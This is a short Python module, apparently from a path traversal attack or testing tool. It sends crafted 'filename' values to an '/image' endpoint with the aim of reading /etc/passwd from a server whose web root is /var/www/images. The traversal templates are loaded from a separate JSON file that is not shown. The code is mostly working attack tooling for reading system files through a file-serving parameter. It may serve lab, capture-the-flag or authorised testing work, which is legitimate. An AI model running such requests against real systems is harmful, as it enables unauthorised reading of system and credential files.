from __future__ import annotations

import json
from pathlib import Path

import httpx

from ..client import Target

PATH = "/image"
PARAM = "filename"
FILE = "/etc/passwd"
START = "/var/www/images"
_DATA = Path(__file__).parent / "data"


def load(name: str) -> list[str]:
    return json.loads((_DATA / f"{name}.json").read_text())


TECHNIQUES = load("techniques")


def build(template: str, file: str, start: str = START) -> str:
    return template.format(rel=file.lstrip("/"), start=start.rstrip("/"))


def text_or_note(resp: httpx.Response) -> str:
    raw = resp.content
    if b"\x00" in raw:
        return f"<non-text body, {len(raw)} bytes>"
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        return f"<non-text body, {len(raw)} bytes>"


def send(url: str, path: str, param: str, value: str, *, session: str | None = None) -> httpx.Response:
    with Target.from_url(url, session=session, http2=False) as t:
        return t.get(f"{path}?{param}={value}")
